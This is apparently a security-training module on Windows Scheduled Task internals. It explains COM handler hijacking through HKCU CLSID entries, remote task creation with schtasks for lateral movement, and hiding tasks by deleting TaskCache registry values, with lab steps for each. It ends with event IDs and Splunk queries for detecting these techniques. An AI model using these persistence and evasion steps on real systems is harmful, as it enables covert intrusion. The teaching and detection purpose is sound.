Scheduled Tasks support multiple execution mechanisms, including traditional `executable actions` and `COM handler–based actions`. When a task uses a COM handler, the Task Scheduler service invokes a registered COM object instead of directly executing a binary. Because COM objects are resolved through the Windows Registry, attackers can abuse or hijack these registrations to achieve stealthy persistence and code execution. Such techniques are often difficult to detect because they do not rely on known executables or command-line actions.

This section focuses on how COM-based scheduled tasks operate and how attackers can manipulate them to establish persistence through `COM handler abuse`, handler `hijacking`, and `DllSurrogate` execution mechanisms.

## Scheduled Task COM handler

When a registered UBPM trigger occurs (the trigger condition that was set during scheduled task creation), the UBPM callback function is executed and searches through an internal list of task triggers to find the correct task action to process. It has two types of actions related to execution: ComHandler Action and Exec Action ([Task Actions](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)). Exec Action is related to non-hosted executables - regular Win32 executables that do not directly interact with UBPM. COMHandler action is related to hosted executables, which are COM classes that interact with UBPM and need to be hosted by a task host client process, `taskhostw.exe`.

The task action type can be found in the task's XML description. For example, the BitLocker scheduled task `\Microsoft\Windows\BitLocker\BitLocker Encrypt All Drives` has a ComHandler action with ClassId `{61BCD1B9-340C-40EC-9D41-D7F1C0632F05}` and `BitLockerEncryptAllDrives` as an argument.

```xml
<?xml version="1.0" encoding="UTF-16"?>
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <SecurityDescriptor>D:P(A;;FRFX;;;AU)(A;;FA;;;SY)</SecurityDescriptor>
    <URI>\Microsoft\Windows\BitLocker\BitLocker Encrypt All Drives</URI>
  </RegistrationInfo>
  <Principals>
    <Principal id="Users">
      <GroupId>S-1-5-4</GroupId>
    </Principal>
  </Principals>
  <Settings>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <RunOnlyIfNetworkAvailable>true</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <UseUnifiedSchedulingEngine>true</UseUnifiedSchedulingEngine>
  </Settings>
  <Triggers>
    <WnfStateChangeTrigger>
      <StateName>7568BCA32B188341</StateName>
    </WnfStateChangeTrigger>
  </Triggers>
  <Actions Context="Users">
    <ComHandler>
      <ClassId>{61BCD1B9-340C-40EC-9D41-D7F1C0632F05}</ClassId>
      <Data><![CDATA[BitLockerEncryptAllDrives]]></Data>
    </ComHandler>
  </Actions>
</Task>
```

The `ClassId` corresponds to a registered COM DLL and can be found in the `Computer\HKEY_CLASSES_ROOT\CLSID` registry path. 

![Process Monitor showing system events generated by COM Scheduled Task execution](images/module-339-050.png)

In our case, the registered COM DLL is `edptask.dll` as shown in the screenshot above.

Let's jump into system events generated by COM Scheduled Task execution using Process Monitor. `Svchost -k netsvc -p` (`UBPM.dll`) is responsible for `taskhostw.exe` process creation.

![Process Monitor showing system events generated by COM Scheduled Task execution](images/module-339-049.png)

After loading the necessary libraries, `taskhostw.exe` starts looking into COMHandler-related registry keys.

![Process Monitor showing system events where taskhostw.exe starts looking into COMHandler related registry keys](images/module-339-048.png)

This is part of the `CoCreateInstance` execution. `CoCreateInstance` creates and default-initializes a single object of the class associated with a specified CLSID.

![Diagram showing CoCreateInstance execution in Process stack](images/module-339-047.png)


If we dig into `taskhostw.exe` internal functions, we will discover that the `ComTaskHost::StartTaskWorker` function is executed. Here, `CoCreateInstance` has two main arguments, where the first argument is `rclsid`, which corresponds to the CLSID associated with code that will be used to create the object (COMHandler), and the 4th argument, which is `riid`, is a reference to the identifier of the interface to be used to communicate with the object, in our case it is `839d7762-5121-4009-9234-4f0d19394f04` and corresponds to ITaskHandler interface.

![Screenshot showing disassembled taskhostw.exe internal function](images/module-339-046.png)

After `CoCreateInstance` is executed, the COMHandler DLL will be loaded by the `taskhostw.exe` process and executed in a new thread.

![Screenshot showing Process Monitor output COMHandler DLL loaded by taskhostw.exe process](images/module-339-045.png)

## COM Scheduled Tasks Hijack

According to Microsoft, COM uses HKEY_CLASSES_ROOT for computer-wide settings but also allows per-user configuration of CLSIDs for greater security and flexibility. COM first consults `HKEY_CURRENT_USER\Software\Classes` before looking under [HKEY_CLASSES_ROOT](https://learn.microsoft.com/en-us/windows/win32/com/classes-and-servers?redirectedfrom=MSDN). This means that attackers would be able to hijack the COMHandler execution by creating the same CLSID entries in the `HKEY_CURRENT_USER` hive and pointing it to a malicious DLL. Let’s create CLSID registry entries for BitLocker Encrypt All Drives Task, with InprocServer32 Default value referencing a malicious DLL.

![Screenshot showing Registry Editor with CLSID registry entries for BitLocker Encrypt All Drives Task with InprocServer32 Default value referencing malicious DLL](images/module-339-044.png)


If we run our task now, the malicious `beacon.dll` will be loaded instead of the benign `edptask.dll`.

![Screenshot showing Process Monitor output showing malicious beacon.dll loaded instead of benign edptask.dll](images/module-339-043.png)

## COM Scheduled Task DllSurrogate

Some COMHandlers can have a `DllSurrogate` property set, and in such cases, the COM DLL will be loaded into a surrogate EXE process, `dllhost.exe`.

![Screenshot showing Registry Editor displaying COMHandlers's DllSurrogate property](images/module-339-042.png)


When such a task is executed, `taskhostw.exe` will make the same `CoCreateInstance` call, but this time it will access `rpcss.dll` and query the `00000134-0000-0000-C000-000000000046` interface, which corresponds to `IRundown`.

![Process Monitor screenshot showing taskhostw.exe (PID 1028) registry and file activity, including queries and DLL access under Windows and HKLM/HKCR paths.](images/module-339-041.png)

`taskhostw.exe` will make an activation request (RPC call) to the DcomLaunch service, which is responsible for launching COM, DCOM, and WinRT servers. This functionality is implemented in `rpcss.dll`. Then, `Svchost -k DcomLaunch` will create a surrogate `DllHost.exe` process.

![Process Monitor screenshot showing svchost.exe registry/file activity and creation of the DllHost.exe process (highlighted).](images/module-339-040.png)

The surrogate process, `DllHost.exe`, will have a `/Processid` argument with the COM DLL CLSID value.

![Process-start details showing SUCCESS for C:\Windows\System32\DllHost.exe launched with /Processid:{GUID} (parent PID 760).](images/module-339-039.png)

After `DllHost.exe` is launched, it will query the related registry keys, and will end up loading the COM DLL specified in the CLSID.

![Process Monitor screenshot showing DllHost.exe (PID 3528) querying COM CLSID registry keys and loading thumbcache.dll.](images/module-339-038.png)

## Summary 

To summarize COM handler execution:

- `Svchost.exe -k netsvcs -p` (`UBPM.dll`) launches `taskhostw.exe`.
- `taskhostw.exe` uses the `CoCreateInstance` WINAPI call to initialize the COM object and load the COMHandler DLL.
- If the COM DLL has a `DllSurrogate` parameter, then `taskhostw.exe` will also execute CoCreateInstance and then make an activation request to `svchost.exe -k DcomLaunch`, which will create the DllHost surrogate process, which will host COMHandler DLL.

![Process flow: svchost.exe -k netsvcs -p loads schedsvc.dll and UBPM.dll, creates taskhostw.exe (COMHandler), which via RPC (rpcss.dll/svchost.exe -k DcomLaunch) spawns DllHost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}.](images/module-339-037.png)


## Practical Task (COM-based persistence)

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the task in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-DC01</code> using the provided credentials.
</p>
    </div>
</div>


1. Copy CLSID of the task "BitLocker Encrypt All Drives" i.e. `{61BCD1B9-340C-40EC-9D41-D7F1C0632F05}`.
2. Create the following Registry Entry in HKCU. And add a custom DLL as the default value. 

  ![Registry Editor showing HKCU\Software\Classes\CLSID\{61BCD1B9-340C-40EC-9D41-D7F1C0632F05}\InprocServer32 with values to create: (Default)=C:\Payload\bitlocker.dll and ThreadingModel=Both.](images/module-339-036.png)

3. Open Procmon to capture events in the background with the following filters: 
  - Process Name is "taskhostw.exe".
  - Operation is "Load Image".
  
  ![Sysinternals Process Monitor ‘Filter’ dialog showing include rules: Process Name = taskhostw.exe and Operation = ‘Load Image’.](images/module-339-035.png)

4. Open the `Task Scheduler` using `taskschd.msc` in Run. Then go to Task Scheduler Library and navigate to `\Microsoft\Windows\BitLocker`. Right click on `BitLocker Encrypt All Drives` task, and select Run option to run the task.

  ![Windows Task Scheduler with BitLocker folder selected; task ‘BitLocker Encrypt All Drives’ is highlighted and the context menu shows Run (annotated ‘Run this task’).](images/module-339-034.png)

5. After running the task, check the Procmon output, and pause the capture to save memory. You can see the DLL load event.

  ![Process Monitor showing taskhostw.exe loading C:\Payload\bitlocker.dll (highlighted), with a popup ‘DLL Loaded: Bitlocker Encrypt CLSID’.](images/module-339-033.png)

The DLL is loaded successfully when this task runs. 

Analyse the events to figure out what else the DLL does on the system.


# Lateral Movement via a Scheduled Task

Schtasks.exe has an interesting argument, `/s`, which lets you specify the name or IP address of a remote computer (by default, a local computer is used). To get more details on how remote scheduled tasks work, let’s dive into the internals of `schtasks.exe` and `taskschd.dll`. We will start by creating a task on the `DC01` host that will spawn the calculator application.

```shell
C:\> schtasks /create /s DCO1 /tn "Schtasks run calc" /tr "cmd /c calc.exe" /sc once /sd 02/02/2026 /st 12:56

SUCCESS: The scheduled task "Schtasks run calc" has successfully been created.
```

When we create a scheduled task, `schtasks.exe` uses the `CoCreateInstance` WINAPI call to initialize the TaskScheduler COM object (`taskschd.dll`) using the `ITaskService` interface.

![Code snippet initializing COM (CoInitializeEx, CoInitializeSecurity) and creating a Task Scheduler ITaskService via CoCreateInstance, with error handling and a check for running as LocalSystem.](images/module-339-052.png)

As a result, we can observe access to the `TaskScheduler` CLSID in the registry and the loading of `taskschd.dll`.

![Process Monitor showing schtasks.exe (PID 4520) querying CLSID registry keys and loading C:\Windows\System32\tasksched.dll (highlighted).](images/module-339-051.png)

Then the `ITaskService::Connect` method is used. When we create a local scheduled task, `serverName` is set to localhost.

```c++
HRESULT Connect(
  [in, optional] VARIANT serverName,
  [in, optional] VARIANT user,
  [in, optional] VARIANT domain,
  [in, optional] VARIANT password
);
```

`ITaskService::Connect` makes TaskSchedulerService map an RPC request to the Endpoint Mapper (EPM) service. We can observe this in network traffic.

![Wireshark packet list showing TCP and DCE/RPC traffic between 10.0.10.100 and 10.0.10.20, including EPM/TaskSchedulerService bind messages and TCP retransmissions, plus NBNS/DNS/ARP packets.](images/module-339-061.png)

After that, another COM object, `CTaskScheduler` (`mstask.dll`), is initialized using the `ITaskScheduler` interface.

![Code snippet calling CoInitializeEx, CoInitializeSecurity, and CoCreateInstance for CLSID_CTaskScheduler (IID_ITaskScheduler), with error handling and an IsMyLocalSystem(pNodeName) check.](images/module-339-060.png)

Then, the `CSchedule::SetTargetComputer` RPC call is used. This call is used to verify whether the user has access to the remote computer and is able to access the `Scheduler` service on the remote computer. It will use the [RegConnectRegistryW](https://learn.microsoft.com/en-us/windows/win32/api/winreg/nf-winreg-regconnectregistryw) WINAPI call to access the `HKEY_LOCAL_MACHINE` registry hive on the target machine and produces the following network winreg traffic.

![Wireshark packet list showing SMB2 traffic between 10.0.10.100 and 10.0.10.20: negotiate and session setup, tree connect to \\dc01\IPC\$, and attempts to open the winreg named pipe (responses include STATUS_PIPE_NOT_AVAILABLE and STATUS_PENDING).](images/module-339-059.png)

Once `schtasks.exe` successfully connects to remote scheduled service, the `ITaskService::GetFolder` method is used to retrieve the task folder. This method checks if the task folder exists in the `Windows\Tasks` folder; otherwise, it creates a new `ITaskFolder` COM object.

![Decompiled Task Scheduler code using a critical section to check whether a folder exists (TaskServiceImpl::FolderExists) and create a new task folder object (TaskFolderImpl::CreateNewObject).](images/module-339-058.png)

Finally, `schtasks.exe` uses the `ITaskFolder::RegisterTaskDefinition` method to register the scheduled task. The `RegisterTaskDefinition` method creates a JOB file (the JOB file specifies the task configuration) on the remote computer within the provided task folder.

![Wireshark packet list showing SMB2 file operations between 10.0.10.100 and 10.0.10.20, including creation, write, and close of Windows\Tasks\Schtasks run calc.job.](images/module-339-057.png)

Then, `RegisterTaskDefinition` uses `SASetNSAccountInformation` to configure the credentials under which all ATSvc tasks run (Task Scheduler Service Remoting Protocol).

![Wireshark packet list showing SMB/SMB2 negotiation and session setup between 10.0.10.100 and 10.0.10.20, a tree connect to \\dc01.corp.local\IPC\$, and creation of the atsvc named pipe.](images/module-339-056.png)

From a remote computer's prospective, `taskcomp.dll` is monitoring the `C:\Windows\Tasks` folder (because Task Scheduler API v1.0 was used).

![Process Monitor showing svchost.exe (PID 1756) reading C:\Windows\System32\taskcomp.dll and monitoring C:\Windows\Tasks for changes.](images/module-339-055.png)

Once the job file is written, the `taskcomp.dll` `CompatibilityAdapter::Register` method is triggered. This method generates an XML Task description and makes an RPC call to `RegisterTask` in the Schedule Service (svchost.exe -k netsvcs -p -s Schedule). The Scheduled service will create related registry keys, task description XML file and registers the UBPM trigger consumer.

![Decompiled code showing RpcSession::RegisterTask called to register a scheduled task, with a branch that includes TASK_USER_CRED (user credentials) when a string is present.](images/module-339-054.png)

## Summary

To summarize the remote scheduled task creation process:

- Schtasks initializes the TaskScheduler COM object (`taskschd.dll`) and uses the `ITaskService::Connect` method to connect to the remote Scheduled Task service.
- `ITaskService::Connect` makes the TaskSchedulerService map an RPC request to the Endpoint Mapper (EPM) service.
- Another COM object, `CTaskScheduler` (`mstask.dll`), is initialized, and the `CSchedule::SetTargetComputer` method is used to verify that the user has access to a remote computer and is able to access the Scheduler Service on the target computer. It uses `RegConnectRegistryW` to access the HKLM registry hive on the remote computer.
- Then, schtasks uses the `ITaskService::GetFolder` method to retrieve the task folder and the `ITaskFolder::RegisterTaskDefinition` method to register a Scheduled Task by creating a job file on the remote computer.
- When a new file is written to the Task folder, the `taskcomp.dll` method `CompatibilityAdapter::Register` makes a RegisterTask RPC call to the Scheduled Service to register a new task. The Scheduled Service will create the related registry keys, the task XML description, and register the UBPM trigger consumers.

![Diagram of remote task creation: schtasks.exe on PC01 uses SMB2 to DC01 (winreg, writes C:\Windows\Task\task.job); DC01 Task Scheduler service (svchost.exe -k netsvcs) creates the task XML and TaskCache registry keys, then launches cmd.exe /c calc.exe.](images/module-339-053.png)

## Practical Task


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the task in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-DC01</code> using the provided credentials. Also, login to remote machine <code>ACADEMY-PTCA-PC01</code> to check for task creation, traffic capture, and event logs.
</p>
    </div>
</div>


Start the monitoring tools, such as ProcMon and Wireshark, and also keep an eye on the event logs. 

1. Copy bat file to the remote machine.

```shell
C:\> mkdir \\pc01\c$\ProgramData\Microsoft\Windows\CustomerExperience\ 
C:\> 
C:\> copy C:\ProgramData\Microsoft\Windows\CustomerExperience\wsqmcons.bat \\pc01\c$\ProgramData\Microsoft\Windows\CustomerExperience\
C:\> 
```

2. Create a remote scheduled task to run the bat file on the remote machine.

```shell
C:\> schtasks /create /s pc01 /tn "MS-Consolidator" /tr "cmd /c C:\ProgramData\Microsoft\Windows\CustomerExperience\wsqmcons.bat" /sc once /sd 04/16/2026 /st 05:56
C:\> 
```

3. Once the task is created successfully, check the analysis from Procmon, Wireshark, and the event logs. Answer the questions based on the analysis.


# Hidden and Direct Scheduled Tasks

When a scheduled task is registered, multiple registry keys are created within the `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree` registry path. Each scheduled task has `Tree`, `Tasks`, and `Trigger` (Plain/Logon/Boot) related registry keys.

To display all registered scheduled tasks, we can use the `schtasks /query` command.

```shell

C:\> schtasks /query

Folder: \
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
CreateExplorerShellUnelevatedTask        N/A                    Running
MicrosoftEdgeUpdateTaskMachineCore       3/19/2026 4:55:12 AM   Ready
MicrosoftEdgeUpdateTaskMachineUA         3/19/2026 5:25:12 AM   Ready
npcapwatchdog                            N/A                    Ready

Folder: \GoogleSystem
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
INFO: There are no scheduled tasks presently available at your access level.

Folder: \GoogleSystem\GoogleUpdater
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
GoogleUpdaterTaskSystem148.0.7730.0{D9D7 3/19/2026 5:28:04 AM   Ready

Folder: \Microsoft
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
INFO: There are no scheduled tasks presently available at your access level.

Folder: \Microsoft\OneCore
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
INFO: There are no scheduled tasks presently available at your access level.

Folder: \Microsoft\Windows
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
Server Initial Configuration Task        N/A                    Disabled

Folder: \Microsoft\Windows\.NET Framework
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
.NET Framework NGEN v4.0.30319           N/A                    Ready
.NET Framework NGEN v4.0.30319 64        N/A                    Ready
.NET Framework NGEN v4.0.30319 64 Critic N/A                    Disabled
.NET Framework NGEN v4.0.30319 Critical  N/A                    Disabled

<SNIP>
```

Schtasks will initialize the TaskScheduler COM object with `taskschd.dll` and make an `SchRpcRetrieveTasks` RPC request to the Scheduled Service (`svchost -k netsvcs -p`). This request will be handled by the Scheduled Service's `RpcServer::EnumFolder` method. It will go through the Tree registry first to enumerate each task and then retrieve each task’s values from the Tasks registry.

![Process Monitor showing svchost.exe (PID 320) reading Task Scheduler TaskCache registry keys under HKLM\...\Schedule\TaskCache\Tree\Test Schtasks and ...\Tasks\{GUID} (e.g., triggers/actions metadata).](images/module-339-070.png)

Going through the Tree registry, the `RpcServer::EnumFolder` method retrieves the task Id, Index, and SD (Security Descriptor) registry values. To get the SD value, it uses the `RegJobSecurityQuery` method, which calls `JobSecurity::StreamIn` function.

![Decompiled function JobSecurity::StreamIn reading a Task Scheduler security descriptor from a registry value (RegQueryValueExW, ‘SD’) and allocating memory for it.](images/module-339-069.png)

If `RpcServer::EnumFolder` is unable to retrieve the task's SD registry value, the task will be skipped.

![Process Monitor showing svchost.exe (PID 320) querying Task Scheduler TaskCache registry keys under HKLM\...\Schedule\TaskCache\Tree, including Test Schtasks.](images/module-339-068.png)

When a scheduled task is registered, after all registry keys are created and the XML task description file is created, the Schedule Service (`schedsvc.dll`) registers `TriggerConsumer` using the UBPM (it is responsible for starting/stopping tasks and managing their actions and triggers). When the Scheduled Service starts, it runs the `JobStore::LoadJobs` method. This method goes through each Scheduled Task index registry (Boot, Logon, Plain, or Maintenance) to enumerate tasks. Here, tasks are stored as subkeys, where the subkey name is the task Id.

![Decompiled function JobStore::GetIndexKeyPath mapping an index to Task Scheduler registry paths: TaskCache\Boot, TaskCache\Logon, TaskCache\Plain, or TaskCache\Maintenance.](images/module-339-067.png)

For each task, the `LoadJobs` method appends the task Id and the `TaskCache\Tasks` registry path to extract the task `Path` value. The `Path` value corresponds to the task name in the Tree registry. Then, the `LoadJobs` method appends the task name and the `TaskCache\Tree` registry path to retrieve the task Id value. Later, the `LoadJobs` method once again appends the task Id and the `TaskCache\Tasks` registry path to collect all task data. In the end, `LoadJobs` uses the collected task data to register UBPM trigger consumers.

![Process Monitor showing svchost.exe (PID 440) querying Task Scheduler TaskCache registry keys, including ...\Tree\NewNewTask and ...\Tasks\{GUID} (highlighted).](images/module-339-066.png)


## Summary

To summarize the process of how the Scheduled Service loads a registered scheduled task with the `JobStore::LoadJobs` method:

- The LoadJobs method enumerates tasks in the Scheduled Task index registry (Boot, Logon, Plain, or Maintenance). Here, each task is stored as a subkey, where the subkey name is the task Id.
- For each task, the LoadJobs method appends the task Id to TaskCache\Tasks to retrieve the task Path value. The Path value contains the task name in the Tree registry.
- For each task, the LoadJobs method appends the task name to TaskCache\Tree to retrieve the task Id value.
- For each task, the LoadJobs method retrieves all task registry values from the Tasks registry.
- For each task, the LoadJobs method registers the UbpmTriggerConsumer.

![Diagram: svchost.exe -k netsvcs -p (schedsvc.dll LoadJobs) reads Task Scheduler TaskCache registry keys under ...\TaskCache\Logon and related ...\Tasks\{F46065B1-CC76-4FAC-92BC-FBCB6E7B6970}/...\Tree\MyTask\Id, then loads UBPM.dll.](images/module-339-065.png)

Based on how the Scheduled Service loads scheduled jobs, it becomes feasible to generate scheduled tasks by directly modifying the registry without utilizing the TaskScheduler COM interface. Direct registry modification will bypass `A scheduled task was created` log events, but it requires the Scheduled Service to restart to load newly created scheduled tasks from the registry. Accessing and making alterations to the `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache` registry requires `SYSTEM`-level permissions. For example, here's a screenshot of a custom tool that accesses and makes alterations to the `TaskCache` registry keys directly using SYSTEM permissions.

![Console output showing creation of Windows Task Scheduler TaskCache registry keys (Plain, Tree, Tasks) for a task GUID and adding values such as Index, Id, SD, Path, Actions, and Triggers.](images/module-339-064.png)

Note that the Scheduled Service doesn't utilize the scheduled task's SD (Security Descriptor) and Index registry values during the loading of scheduled jobs, despite their relevance when attempting to retrieve all registered scheduled tasks. Therefore, removing the SD or Index registry values can effectively hide the scheduled task without impeding its execution by the Scheduled Service.

![Registry Editor showing HKLM\...\Schedule\TaskCache\Tree\T1053_005_OnLogon with values Id (GUID) and Index = 2.](images/module-339-063.png)

While employing a more covert method to create a scheduled task, it remains detectable through registry Modify/Delete logging (Sysmon Event Id 13/Event Id 12) or by monitoring `Microsoft-Windows-TaskScheduler/Operational` logs associated with job execution (such as Task triggered on scheduler, Task Started or Action started, Created Task process).

![Windows Event Viewer, TaskScheduler Event 200: Task Scheduler launched cmd.exe for task \MSUpdate 1.0 (instance GUID shown).](images/module-339-062.png)


# Detection of Scheduled Task Persistence

Based on the previous Scheduled Task creation and execution analysis, we can identify important event logs and develop multiple detection queries targeting different attack stages and areas. Let's start with the event logs, and then we'll go through the Splunk queries. 

## Important Windows Events

The `Other Object Access Events` policy setting allows you to audit events generated by the management of task scheduler jobs or COM+ objects.

![Windows policy dialog ‘Audit Other Object Access Events’ explaining it audits Task Scheduler job and COM+ catalog events (create/delete/enable/disable/update).](images/module-339-076.png)

When this policy is enabled, we will collect the following events in the Windows Security Log. All Scheduled Task-related security events include information about the user, task name, and the task content, where task content contains the entire task XML description. In case a Scheduled Task is updated (Event ID 4702), the task content will contain the updated task description.

### 4698: A scheduled task was created. 

![Windows Event Viewer (Security) showing Event ID 4698: ‘A scheduled task was created,’ with task name \WindowsCMDTask1.](images/module-339-075.png)

### 4699: A scheduled task was deleted.

![Windows Event Viewer (Security) showing Event ID 4699: ‘A scheduled task was deleted,’ for task \WindowsCMDTask1.](images/module-339-074.png)

### 4700: A scheduled task was enabled.

![Windows Event Viewer (Security) showing Event ID 4700: ‘A scheduled task was enabled,’ for task \WindowsCMDTask1.](images/module-339-073.png)

### 4701: A scheduled task was disabled.

![Windows Event Viewer (Security) showing Event ID 4701: ‘A scheduled task was disabled,’ for task \WindowsCMDTask1.](images/module-339-072.png)

### 4702: A scheduled task was updated.

![Windows Event Viewer (Security) showing Event ID 4702: ‘A scheduled task was updated,’ for task \WindowsCMDTask1 (user CORP\Administrator).](images/module-339-071.png)

### TaskScheduler Operational Events

For more advanced logging, we can utilize the TaskScheduler ETW provider `Microsoft-Windows-TaskScheduler/Operational`. To enable logging, we can use the following `wevtutil` command.

```shell
C:\> wevtutil set-log Microsoft-Windows-TaskScheduler/Operational /enabled:true
```

### 106 - Task registered

![Windows Event Viewer (TaskScheduler/Operational) Event ID 106: user S-1-5-18 (SYSTEM) registered scheduled task \WindowsCMDTask1.](images/module-339-089.png)

### 140 - Task registration updated

![Windows Event Viewer (TaskScheduler/Operational) Event ID 140: user CORP\Administrator updated scheduled task \WindowsCMDTask1.](images/module-339-088.png)

### 141 - Task registration deleted

![Windows Event Viewer (TaskScheduler/Operational) showing Event ID 141: user CORP\Administrator deleted scheduled task \WindowsCMDTask1.](images/module-339-087.png)

### 142 - Task disabled

![Windows Event Viewer (TaskScheduler/Operational) showing Event ID 142: System disabled scheduled task \WindowsCMDTask1.](images/module-339-086.png)

### 100 - Task started

![Windows Event Viewer (TaskScheduler/Operational) Event ID 100: Task Scheduler started task \WindowsCMDTask1 for NT AUTHORITY\SYSTEM.](images/module-339-085.png)

### 102 - Task completed

![Windows Event Viewer (TaskScheduler/Operational) showing Event ID 102 ‘Task completed’: \Microsoft\Windows\WindowsUpdate\Scheduled Start finished for NT AUTHORITY\SYSTEM.](images/module-339-084.png)

### 103 - Action start failed

![Windows Event Viewer (TaskScheduler/Operational) showing multiple Error entries, Event ID 103: Action start failed for task \Microsoft\Windows\Wininet\CacheTask.](images/module-339-083.png)

### 107 - Task triggered on scheduler

![Windows Event Viewer (TaskScheduler/Operational) Event ID 107: Task \WindowsCMDTask1 triggered on schedule (time trigger) and launched (instance GUID shown).](images/module-339-082.png)

### 110 - Task triggered by user

![Windows Event Viewer (TaskScheduler/Operational) Event ID 110: task triggered by user; Task Scheduler launched \Microsoft\Windows\WDI\ResolutionHost for Administrator (instance GUID shown).](images/module-339-081.png)

### 129 - Created task process

![Windows Event Viewer (TaskScheduler/Operational) Event ID 129: task \WindowsCMDTask1 created a process, launching cmd.exe (PID 6284).](images/module-339-080.png)

### 200 - Action started

![Windows Event Viewer (TaskScheduler/Operational) Event ID 200: action started—Task \WindowsCMDTask1 launched cmd.exe (instance GUID shown).](images/module-339-079.png)

If you open the XML view for any event, you can get more details, such as the process ID.

![Windows Event Viewer (TaskScheduler/Operational) Event ID 200 in XML view showing action start for task \WindowsCMDTask1 running cmd.exe, with EnginePID 6284 highlighted.](images/module-339-078.png)

### 201 - Action completed

![Windows Event Viewer (TaskScheduler/Operational) Event ID 201: Action completed—Task Scheduler finished a task action (cmd.exe) with return code 0.](images/module-339-077.png)

The `Microsoft-Windows-TaskScheduler/Operational` logs provide many more events to track scheduled task creation and execution.


---


## Process creation detection related to scheduled task creation

This search aims to detect instances where scheduled tasks may have been created or manipulated using either schtasks.exe or the Task Scheduler Management Console (mmc.exe).

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 (process_name=schtasks.exe AND process="*/create*") OR (process_name=mmc.exe AND process="*taskschd.msc*")
| table _time, host, user, process
```

![Splunk search for Sysmon process-creation events (schtasks.exe /create or taskschd.msc), showing a results table with three events on host DC01 by user Administrator.](images/module-339-090.png)

---

## PowerShell command detection related to scheduled task creation

This search aims to analyze PowerShell logs to detect the creation or manipulation of scheduled tasks, specifically focusing on PowerShell commands related to creating scheduled tasks using `Register-ScheduledTask` or COM object creation for the `Schedule.Service` object.

```spl
index=main source="WinEventLog:Windows PowerShell" ("*Register-ScheduledTask*" OR ("*New-Object*" AND "*-ComObject*" AND "*Schedule.Service*")) AND NOT ("*Microsoft.PowerShell.Core\\Export-ModuleMember*")
| rex field=_raw "CommandLine=(?P<cmd>.*)"
| table _time, cmd
```

![Splunk ‘New Search’ screenshot showing a query for Windows PowerShell events related to scheduled-task creation; results table lists two commands: New-Object -ComObject Schedule.Service and Register-ScheduledTask "Calc ScheduledTask".](images/module-339-091.png)

## Loaded Taskschd.dll detection

`Taskschd.dll` is a client-side DLL used to interact with the Task Scheduler COM interface to enumerate registered tasks, register new tasks, or manually start/stop a task. By monitoring the `taskschd.dll` usage we should be able to track processes trying to interact with the Scheduled Service.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=7 ImageLoaded="*taskschd.dll"
| table _time, host, user, Image, ImageLoaded
```

![Splunk search for Sysmon Event ID 7 (image load) where taskschd.dll is loaded, showing a table of 26 events on host DC01 with user, process image, and loaded DLL path.](images/module-339-092.png)

## Scheduled Task execution

`Svchost NetSvcs` will be the parent process for Scheduled Task execution where `ExecAction` is used.


```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 ParentImage="*svchost.exe" AND ParentCommandLine ="*-k netsvcs -p*"
| table _time, host, user, CommandLine, ParentCommandLine
```

![Splunk search for Sysmon Event ID 1 where parent is svchost.exe -k netsvcs -p (Schedule), showing a table of 35 process-creation events on host DC01 with command line and parent command line.](images/module-339-093.png)

## COM Scheduled Task execution

This search aims to detect COMHandler DLL execution. When COM DLL is used as action for Scheduled Task, taskhostw.exe process will load DLL and execute it in separate thread and if COM DLL has a surrogate parameter set it will be executed inside DllHost.exe process.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=7 (Image="*\\taskhostw.exe" OR Image="*\\dllhost.exe")
| table _time, host, user, Image, ImageLoaded
```

![Splunk search for Sysmon Event ID 7 (image load) by taskhostw.exe or dllhost.exe, showing a results table of 540 events with time, host, user, image, and loaded DLL.](images/module-339-094.png)

## Scheduled Task XML file Creation

This search aims to detect all instances of file creation inside the Task Store shadow copy location `C:\\Windows\\System32\\Tasks\\*`.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=11 file_path="C:\\Windows\\System32\\Tasks\\*"
| table _time, host, user, process_path, process_id, file_path
```

![Splunk search for Sysmon Event ID 11 (file create) under C:\Windows\System32\Tasks\, showing three events on host DC01 by SYSTEM with svchost.exe writing scheduled-task files.](images/module-339-095.png)

## Scheduled Task Registry Creation

This search aims to detect all instances of Scheduled Task registry entry creation or modification.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=12 OR EventCode=13) TargetObject="*\\CurrentVersion\\Schedule\\TaskCache\\Tree*"
| table _time, host, user, EventDescription, process_path, TargetObject
```
![Splunk search showing Sysmon registry events (Event ID 12/13) for Task Scheduler TaskCache ...\TaskCache\Tree\*, with a results table of 24 entries on DC01 by SYSTEM (svchost.exe).](images/module-339-096.png)

## RPC requests to ATSvc service

This search detects RPC requests to the `ATSvc` service.

```spl
index=zeek sourcetype=bro_dce_rpc named_pipe="*\\atsvc"
